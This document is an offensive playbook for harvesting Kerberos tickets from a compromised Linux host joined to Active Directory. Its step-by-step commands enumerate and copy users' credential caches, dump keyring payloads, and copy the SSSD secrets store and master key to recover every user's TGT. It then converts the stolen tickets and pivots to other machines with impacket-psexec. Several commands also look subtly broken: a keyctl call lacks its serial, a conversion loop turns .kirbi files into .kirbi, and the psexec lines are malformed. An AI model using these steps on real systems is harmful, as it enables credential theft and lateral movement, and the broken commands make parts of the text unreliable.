# Harvesting Kerberos Tickets from Linux

## Linux Credential Cache Storage Model

**When to use:** Immediately after gaining a Linux foothold on a host that participates in an Active Directory domain, before running any Kerberos tooling. Ticket location determines every later action.

Linux Kerberos supports these credential-cache backends. The effective default is `default_ccache_name` in `/etc/krb5.conf`; when absent, the distribution's own default applies — read the file rather than assuming.

| Backend | Typical path | Notes |
|---|---|---|
| `FILE:` | `/tmp/krb5cc_<uid>` | Single-file ccache. Most common on legacy setups. |
| `DIR:` | `/run/user/<uid>/krb5cc` | Directory-backed, one file per service ticket. systemd-logind default on modern distros. |
| `KEYRING:` | `KEYRING:persistent:<uid>`, `KEYRING:session` | Stored in kernel keyring; cleared at logout when session-scoped. |
| `KCM:` | `<uid>` via SSSD `kcm` daemon | Cached via `/var/run/kcm/kcmsock`; persisted encrypted on disk. |
| `MEMORY:` | process-local | Created by libraries such as `gssproxy`, `sshd`. Extract via `/proc/<pid>`. |

MIT and Heimdal additionally support `KEY_SPEC_THREAD_KEYRING` and `KEY_SPEC_USER_KEYRING` scopes — enumerate all keyring types for the compromised UID.

**Preconditions:** shell access as any local user; `sudo` or root materially widens coverage.

**Action 1 — Identify the backend for a running daemon.**

Read `KRB5CCNAME` out of a process environment instead of guessing:

```bash
sudo sh -c 'tr "\0" "\n" < /proc/<pid>/environ | grep -i krb5ccname'
```

Check interesting PIDs: `httpd`/`apache2`, `sshd`, `gssproxy`, `sssd`, `kcm`, `smbd`, `nfsd`, `postgresql`.

**Action 2 — Read the configured default.**

```bash
grep -r default_ccache_name /etc/krb5.conf /etc/krb5.conf.d/ 2>/dev/null
```

---

## Enumerating Active Caches

**When to use:** Before extraction, so you do not miss a high-value TGT belonging to a privileged user.

**Action 1 — Enumerate registered caches and current tickets.**

```bash
klist -l
klist -A
```

**Action 2 — Enumerate persistent keyrings for the UID.**

```bash
sudo keyctl get_persistent @u
sudo keyctl show "$(sudo keyctl get_persistent @u)"
```

**Action 3 — Sweep filesystem cache locations.**

```bash
sudo ls -al /tmp/krb5cc_* /run/user/*/krb5cc* /var/tmp/krb5cc_* 2>/dev/null
```

**Action 4 — Find every process exposing a cache environment variable.**

```bash
sudo find /proc -maxdepth 2 -name environ -exec sh -c 'tr "\0" "\n" < "$1" | grep -l KRB5CCNAME' _ {} \;
```

**Action 5 — Find `MEMORY:` caches.**

```bash
sudo ls -l /proc/*/fd/* 2>/dev/null | grep -i krb5
sudo find /proc/[0-9]*/fd -lname '*krb5cc*' 2>/dev/null
```

> Result interpretation: `klist` + `keyctl` + `/proc` together tell you whether tickets live in files, keyrings, or KCM. Pick the extraction method accordingly.

---

## Keyring Extraction (KEYRING: backends)

**When to use:** `default_ccache_name` is `KEYRING:*`, or `klist -l` shows no file/DIR cache for the target UID.

**Preconditions:** `keyctl` from `keyutils` installed; kernel **2.6.10+** (keyctl syscall introduction) for the keyring syscall path; `sudo` to reach another user's persistent keyring.

Keyring ccache entries are stored as **components** (default principal and credentials), not as a complete MIT ccache with header — unlike `FILE:` caches. Reconstruction is required.

**Action 1 — Locate the target keyring.**

```bash
KRING=$(sudo keyctl get_persistent @u)
sudo keyctl show "$KRING"
```

Record each key serial and the principal attached to it.

**Action 2 — Dump raw key payloads.**

```bash
sudo keyctl pipe <serial> > /tmp/key_blob
```

Repeat for every relevant serial.

**Action 3 — Reconstruct into a usable MIT ccache.**

Use `tickey` or the `hercules.sh` script from the *Kerberos Credential Thievery (GNU/Linux)* work, which rebuilds components into a file ccache.

**Action 4 — Validate and convert.**

```bash
klist -f /tmp/reconstructed.ccache
python3 ticketConverter.py /tmp/reconstructed.ccache /tmp/out.kirbi
```

**Action 5 — Repeat for every UID and keyring scope** — persistent, session, and per-thread rings of daemons that fork helper threads.

---

## Manual KEYRING Workflow

**When to use:** You want to avoid third-party tooling, or `tickey` is unavailable on the implant host.

**Preconditions:** `keyutils` installed, kernel 2.6.10+, `sudo` for cross-UID access.

```bash
KRING=$(keyctl get_persistent @u)
keyctl show $KRING
keyctl pipe > /tmp/key_blob
```

**Action — Reconstruct, then validate, then convert.**

```bash
klist -f /tmp/key_blob
# rebuild with tickey / hercules.sh, then:
klist -f /tmp/rebuilt.ccache
python3 ticketConverter.py /tmp/rebuilt.ccache /tmp/rebuilt.kirbi
```

---

## File and DIR Cache Theft

**When to use:** Backend is `FILE:` or `DIR:` — the simplest and highest-yield case.

**Preconditions:** read access to the cache path; `sudo` when the cache is owned by another user.

**Action 1 — Copy single-file caches.**

```bash
sudo cp /tmp/krb5cc_1000 /tmp/websvc.ccache
```

**Action 2 — Copy directory caches wholesale.**

Directory caches hold one file per service ticket — compress the whole directory to preserve the TGT/TGS pairing.

```bash
sudo cp -r /run/user/1000/krb5cc /tmp/user1000_dircc
tar czf /tmp/user1000_dircc.tgz -C /tmp user1000_dircc
```

**Action 3 — Fix ownership and permissions for your tooling.**

```bash
sudo chmod 600 /tmp/*.ccache /tmp/user1000_dircc/*
sudo chown -R $USER /tmp/*.ccache /tmp/user1000_dircc
```

**Action 4 — Point tooling directly at a directory cache.**

```bash
KRB5CCNAME=DIR:/tmp/user1000_dircc impacket-psexec -target-ip 10.0.0.5 -target-domain LAB -username svc -password 'x' 'LAB/user1000_dircc'
```

**Action 5 — Validate what you captured.**

```bash
klist -f /tmp/websvc.ccache
```

---

## KCM Cache Dumping (SSSD kcm)

**When to use:** `default_ccache_name = KCM:` or `klist -l` lists KCM-managed caches.

**Preconditions:** `kcm` daemon running; for live queries you generally need **UID 0** or membership in the `kcm` SELinux domain — `kcm` enforces per-UID ACLs delegated from SSSD. Without root, escalate (e.g. compromise `sssd_kcm`) first.

**Action 1 — Confirm KCM usage.**

```bash
grep -r default_ccache_name /etc/krb5.conf
klist -l
ls -l /var/run/kcm/kcmsock /run/.heim_org.h5l.kcm-socket 2>/dev/null
```

**Action 2 — Enumerate caches over the socket.**

```bash
sudo kcm_ctl list
```

**Action 3 — Extract a single cache and validate.**

```bash
sudo kcm_ctl get 1000 0 > /tmp/1000.kcm.ccache
KRB5CCNAME=/tmp/1000.kcm.ccache klist
```

**Action 4 — Offline extraction (preferred when socket ACLs block you).**

Copy the SSSD secret store and its master key, then decrypt offline with `SSSDKCMExtractor` or equivalent:

```bash
sudo cp /var/lib/sss/secrets/secrets.ldb /tmp/
sudo cp /var/lib/sss/secrets/.secrets.mkey /tmp/
```

With the master key, every user's TGT becomes recoverable without touching the live daemon.

---

## Tickey

**When to use:** Automated keyring harvesting that yields MIT-compatible cache files directly.

**Preconditions:** `tickey` binary on the implant host; `sudo` for other users' persistent keyrings; kernel 2.6.10+.

```bash
/tmp/tickey -i
```

**Action — Enumerate all keyrings, reconstruct ccaches, and verify.**

```bash
klist -f /tmp/krb5cc_*.ccache
```

Outputs feed directly into `impacket-*`, `kerberoast`-style tooling, and `klist`.

---

## Kerbtool

**When to use:** You need `.kirbi` for Windows-side tooling, or you want to mint additional service tickets from a stolen cache without re-touching the victim.

**Preconditions:** Go-built `kerbtool` binary on the host.

**Action 1 — Convert a stolen MIT ccache to `.kirbi`.**

```bash
./kerbtool --convert --in /tmp/websvc.ccache --out websvc.kirbi
```

**Action 2 — Request a new service ticket using the extracted cache.**

```bash
KRB5CCNAME=/tmp/websvc.ccache ./kerbtool --ask --spn cifs/fileserver.lab.local
```

**Action 3 — Parse or inspect an existing cache.**

```bash
./kerbtool --list
```

---

## End-to-End Harvest Sequence

**When to use:** Standard run-of-play on a compromised domain-joined Linux host.

**Action 1 — Backdoor persistence of the harvest**

```bash
sudo cp -a /var/lib/sss/secrets/secrets.ldb /tmp/ 2>/dev/null
sudo cp -a /var/lib/sss/secrets/.secrets.mkey /tmp/ 2>/dev/null
```

**Action 2 — Sweep every cache backend**

```bash
klist -l; klist -A
sudo keyctl show "$(sudo keyctl get_persistent @u)"
sudo ls -al /tmp/krb5cc_* /run/user/*/krb5cc* 2>/dev/null
sudo kcm_ctl list 2>/dev/null
```

**Action 3 — Extract according to backend**

```bash
/tmp/tickey -i
sudo cp -r /run/user/1000/krb5cc /tmp/dircc
```

**Action 4 — Normalize everything to `.kirbi`**

```bash
for f in /tmp/*.ccache /tmp/*.kirbi; do python3 ticketConverter.py "$f" "${f%.*}.kirbi"; done
```

**Action 5 — Validate each artifact before use**

```bash
KRB5CCNAME=/tmp/websvc.ccache klist
```

**Action 6 — Pivot**

```bash
KRB5CCNAME=DIR:/tmp/dircc impacket-psexec -target-ip 10.0.0.5 'LAB/user'
```
